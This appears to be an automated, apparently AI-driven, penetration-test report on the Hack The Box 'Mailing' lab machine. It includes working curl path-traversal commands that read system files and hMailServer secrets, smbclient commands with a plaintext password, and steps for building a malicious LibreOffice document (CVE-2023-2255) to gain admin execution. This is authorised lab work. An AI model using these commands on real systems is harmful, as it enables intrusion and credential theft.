# Mailing (HTB machine 600)

- **Difficulty** 44 (Easy), Windows
- **Started** 2026-11-27T10:57:31Z, IP `10.129.232.39`
- **ArTeX task** 126
- **User flag** `1178e5f7e9f0ad56b58660dcf8d02a0b` — accepted
- **Root flag** `ac3bd64f7c52479498a52dcf4e1a5b99` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 174 blobs referencing `10.129.232.39`.
- ArTeX task `126`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — Unauthenticated path traversal / arbitrary file read in download.php (finding #254, `path-traversal`)
  - **high** — download.php?file= on mailing.htb (IIS/PHP) is an unauthenticated path traversal that reads arbitrary files on the server, leaking hMailServer.ini admin hash … (finding #255, `path traversal / arbitrary file read (LFI)`)
  - **high** — The 'Important Documents' SMB share is world-writable to user maya and is auto-opened by a LocalAdmin cleanup process with a vulnerable LibreOffice 7.4.0.1 … (finding #256, `local privilege escalation via writable share + outdated LibreOffice (CVE-2023-2255)`)

## Evidence-backed expansion

### Enumeration

- Asset: http://10.129.232.39/download.php — vhost mailing.htb (HTB "Mailing", Windows Server, IIS 10.0, X-Powered-By: PHP/8.3.3). (finding #254)
- Parameter: file (GET). (finding #254)
- Base directory: C:/wwwroot/instructions/ (also reachable as C:/wwwroot/ one level up). (finding #254)
- Related endpoints: index.php (links download.php?file=instructions.pdf), the same handler serving the legitimate instructions.pdf download. (finding #254)
- Credentials disclosed by the read: hMailServer [Security] AdministratorPassword and [Database] Password (both in hMailServer.ini). (finding #254)
- Asset: http://10.129.232.39/ — vhost mailing.htb, Server: Microsoft-IIS/10.0, X-Powered-By: PHP/8.3.3. (finding #255)
- Endpoint: GET /download.php, parameter file (base directory C:/wwwroot/instructions/). (finding #255)
- Also reachable: index.php (same site root). (finding #255)
- Read scope: entire C: volume accessible to the IIS app-pool identity (system files, application config, mail server binaries/logs/data, webroot). (finding #255)
- Asset: 10.129.232.39 (MAILING, Windows, IIS 10.0 / hMailServer) (finding #256)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #254 (high, `path-traversal`) — Unauthenticated path traversal / arbitrary file read in download.php**
- **Attack path:** http://10.129.232.39/download.php (vhost mailing.htb) takes the GET parameter file, concatenates it directly onto the hard-coded base directory C:/wwwroot/instructions/, and echoes the file with file_get_contents() when file_exists() is true. Because the parameter is never canonicalised or restricted, an unauthenticated attacker can escape the base directory with ../ sequences and read any file the IIS application-pool account can access (proven: C:/Windows/win.ini, the site source, the on-disk user flag, and hMailServer configuration/logs).
- **Reproduction / commands:** (1) Map the vhost and confirm the baseline download works: echo "10.129.232.39 mailing.htb" >> /etc/hosts curl -sg --noproxy '*' -H 'Host: mailing.htb' \ 'http://10.129.232.39/download.php?file=instructions.pdf' -o instructions.pdf (2) Read the vulnerable handler's own source by traversing one level up: curl -sg --noproxy '*' -H 'Host: mailing.htb' \ 'http://10.129.232.39/download.php?file=../download.php' (3) Read an out-of-webroot system file: curl -sg --noproxy '*' -H 'Host: mailing.htb' \ 'http://10.129.232.39/download.php?file=../../../../Windows/win.ini' (4) Exfiltrate the on-host user flag: curl -sg --noproxy '*' -H 'Host: mailing.htb' \ 'http://10.129.232.39/download.php?file=../../../../wwwroot/instructions/user.txt'

**Finding #255 (high, `path traversal / arbitrary file read (LFI)`) — download.php?file= on mailing.htb (IIS/PHP) is an unauthenticated path traversal that reads arbitrary files on the server, leaking hMailServer.ini admin hash and other secrets.**
- **Attack path:** http://10.129.232.39/download.php (vhost mailing.htb, Microsoft-IIS/10.0 + PHP/8.3.3) concatenates the attacker-controlled file GET parameter onto the fixed prefix C:/wwwroot/instructions/ and returns the file with readfile()/file_get_contents() without any sanitisation or containment check. An unauthenticated attacker can therefore read any file the IIS application-pool account can open on the Windows host — including C:\Windows\win.ini, hMailServer.ini (mail-server admin + DB passwords), the hMailServer event handler, live mail-server logs and the hMailServer database — and these secrets were then used to obtain a foothold and both flags on the box. Duplicate note: this is the same …
- **Reproduction / commands:** (1) `bash # 0) vhost (no DNS for HTB vhosts) - or just send the Host header echo "10.129.232.39 mailing.htb" >> /etc/hosts # 1) Prove traversal to a file outside the webroot (system file) curl --noproxy '*' -sS -H 'Host: mailing.htb' \ …

**Finding #256 (high, `local privilege escalation via writable share + outdated LibreOffice (CVE-2023-2255)`) — The 'Important Documents' SMB share is world-writable to user maya and is auto-opened by a LocalAdmin cleanup process with a vulnerable LibreOffice 7.4.0.1 (CVE-2023-2255), so a …**
- **Attack path:** The Important Documents SMB share on 10.129.232.39 (MAILING) is writable by the unprivileged account maya, and its contents are opened automatically by a cleanup process running as the LocalAdmin account using LibreOffice 7.4.0.1, which is vulnerable to CVE‑2023‑2255 (a document's office:load-finished event listener can invoke macro:shell() without prompting). Dropping a crafted .odt on the share therefore executes arbitrary cmd.exe commands as LocalAdmin; this was used to read both protected flags.
- **Reproduction / commands:** (1) Confirm the share is writable and otherwise empty as maya: smbclient -L //10.129.232.39 -U 'maya%m4y4ngs4ri' -m SMB3 smbclient '//10.129.232.39/Important Documents' -U 'maya%m4y4ngs4ri' -m SMB3 -c 'ls' (2) Confirm the vulnerable LibreOffice build (via the already-known LFI, read-only): curl --noproxy '*' -sS -H "Host: mailing.htb" \ "http://10.129.232.39/download.php?file=../../Program%20Files/LibreOffice/program/version.ini" → MsiProductVersion=7.4.0.1. (3) Build the weaponised .odt: extract the template, replace the %PAYLOAD% placeholder inside the office:load-finished event listener with the command (spaces URL-encoded as %20), and re-zip. The listener is: <script:event-listener script:language="ooo:script" … (4) Upload it to the share (the cleanup polls this directory): smbclient '//10.129.232.39/Important Documents' -U 'maya%m4y4ngs4ri' -m SMB3 \

### Privilege escalation

- **Finding #254 (high) — Unauthenticated path traversal / arbitrary file read in download.php:** http://10.129.232.39/download.php (vhost mailing.htb) takes the GET parameter file, concatenates it directly onto the hard-coded base directory C:/wwwroot/instructions/, and echoes the file with file_get_contents() when file_exists() is true. Because the parameter is never canonicalised or restricted, an unauthenticated attacker can escape the base directory with ../ sequences and read any file the IIS application-pool account can access (proven: C:/Windows/win.ini, the site …
- **Finding #255 (high) — download.php?file= on mailing.htb (IIS/PHP) is an unauthenticated path traversal that reads arbitrary files on the server, leaking hMailServer.ini …:** http://10.129.232.39/download.php (vhost mailing.htb, Microsoft-IIS/10.0 + PHP/8.3.3) concatenates the attacker-controlled file GET parameter onto the fixed prefix C:/wwwroot/instructions/ and returns the file with readfile()/file_get_contents() without any sanitisation or containment check. An unauthenticated attacker can therefore read any file the IIS application-pool account can open on the Windows host — including C:\Windows\win.ini, hMailServer.ini (mail-server admin + …
- **Finding #256 (high) — The 'Important Documents' SMB share is world-writable to user maya and is auto-opened by a LocalAdmin cleanup process with a vulnerable LibreOffice …:** The Important Documents SMB share on 10.129.232.39 (MAILING) is writable by the unprivileged account maya, and its contents are opened automatically by a cleanup process running as the LocalAdmin account using LibreOffice 7.4.0.1, which is vulnerable to CVE‑2023‑2255 (a document's office:load-finished event listener can invoke macro:shell() without prompting). Dropping a crafted .odt on the share therefore executes arbitrary cmd.exe commands as LocalAdmin; this was used to …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 600).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=126` has status `done`, completed `2026-11-27T11:16:59.820007+00:00`.
- Findings recorded for this task: 3 (finding IDs #254, #255, #256).
- Measured impact recorded in finding reports: #254: Executed live, read-only, against 10.129.232.39: Data actually retrieved: 6 distinct files — C:/Windows/win.ini (92 bytes), C:/wwwroot/download.php (source), C:/wwwroot/index.php (source), C:/Windows/System32/drivers/etc/hosts, C:/Program Files … | #255: Executed live, read-only, against 10.129.232.39: 8 distinct files read unauthenticated through one parameter: C:/Windows/win.ini; C:/Program Files (x86)/hMailServer/Bin/hMailServer.ini; .../Events/EventHandlers.vbs (995 bytes); .../Logs/hmailserver_2026-11-27.log (92,548 bytes) …

### Source references

- Queue entry: `notes/queue.json` (id 600, slug `mailing-600`, state `solved`, retired `true`).
- Task record: `data/tasks/126/` (40 files; task name `HTB Mailing (10.129.232.39)`).
- Local ARTEX task DB findings: #254, #255, #256.
- Captured transcripts: `data/transcripts/conv-255.jsonl`, `data/transcripts/conv-256.jsonl`, `data/transcripts/conv-257.jsonl`, `data/transcripts/exp126-planner.jsonl`, `data/transcripts/exp126-worker-i1626.jsonl`, `data/transcripts/exp126-worker-i1630.jsonl`, `data/transcripts/exp126-worker-i1637.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 174 blobs referencing `10.129.232.39`.
- Historical ARTEX run log: `.work/logs/box-600.log` (main checkout).
